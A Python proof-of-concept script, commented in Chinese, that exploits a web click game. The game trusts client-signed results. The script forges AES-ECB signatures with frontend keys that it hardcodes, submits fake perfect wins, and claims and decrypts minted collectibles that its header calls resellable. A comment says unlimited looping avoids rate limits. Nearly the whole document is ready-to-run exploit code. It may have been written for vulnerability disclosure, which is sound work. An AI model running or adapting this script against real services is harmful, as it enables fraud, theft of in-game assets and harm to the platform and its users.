#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
点击游戏 submitResult 采信客户端签名结果 → 伪造满分胜利 → 铸造可转售藏品

依赖: pip install requests pycryptodome
用法:
  BASE=https://target \
  TOKEN='<普通用户 Bearer token>' \
  SIGN_KEY=16308B814B3E3CEC160BDCD8B56E3FD3 \
  ASSET_KEY=6DF3AE10ADB6B41405DE92C1300CEA6A \
  python3 poc_click_game.py

改动点只有三个环境变量：BASE / TOKEN / 两把前端密钥（从目标生产包重新提取，见正文）。
"""
import os
import sys
import time
import json
import base64
from urllib.parse import quote

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = os.getenv("BASE", "https://target.example").rstrip("/")
TOKEN = os.getenv("TOKEN", "<REDACTED>")
SIGN_KEY = bytes.fromhex(os.getenv("SIGN_KEY", "16308B814B3E3CEC160BDCD8B56E3FD3"))
ASSET_KEY = bytes.fromhex(os.getenv("ASSET_KEY", "6DF3AE10ADB6B41405DE92C1300CEA6A"))

s = requests.Session()
s.trust_env = False                      # 本机代理会把 200 变 403/代理页
H = {"Authorization": "Bearer " + TOKEN}


def make_sign(game_id, status=2, hits=30):
    """前端算法：AES-128-ECB/PKCS7(hex输出) over qs.stringify({id,status,result,ts})"""
    result = ",".join(["1"] * hits)      # 30/30 全中
    ts = str(int(time.time() * 1000))
    plain = f"id={game_id}&status={status}&result={quote(result, safe='')}&ts={ts}"
    ct = AES.new(SIGN_KEY, AES.MODE_ECB).encrypt(pad(plain.encode(), 16))
    return ct.hex(), plain


def decrypt_asset(text):
    ct = base64.b64decode(text.strip())
    return json.loads(unpad(AES.new(ASSET_KEY, AES.MODE_ECB).decrypt(ct), 16))


def main():
    lv = s.get(f"{BASE}/memenana/click_game/levelInfo", headers=H, timeout=15).json()
    print("[levelInfo]", lv)             # 关注 id(关卡)、token(剩余开局次数)

    for i in range(3):                   # 无限循环也不触发频控，示例只跑 3 轮
        gid = s.get(f"{BASE}/memenana/click_game/begin", headers=H, timeout=15).json()["id"]
        print(f"[begin] round={i+1} gameId={gid}")

        sign, plain = make_sign(gid)
        r = s.post(f"{BASE}/memenana/click_game/submitResult",
                   headers=H, data={"sign": sign}, timeout=15).json()
        print("[submitResult]", r)
        if r.get("result") != "success":
            print("[!] 服务端未采信，签名原文:", plain)
            return

        drop = s.post(f"{BASE}/memenana/receiveDrop",
                      headers=H, data={"id": r["bananaRecordId"]}, timeout=15).json()
        print("[receiveDrop]", drop)
        if drop.get("result") != "success":
            return

        aid = drop.get("assetId")
        raw = s.get(f"{BASE}/asset/get/{aid}", headers=H, timeout=15).text
        try:
            asset = decrypt_asset(raw)
            print("[asset]", json.dumps(asset, ensure_ascii=False)[:400])
        except Exception as e:
            print("[asset raw]", raw[:200], e)

        time.sleep(2)

    print("[levelInfo after]", s.get(f"{BASE}/memenana/click_game/levelInfo",
                                     headers=H, timeout=15).json())


if __name__ == "__main__":
    main()
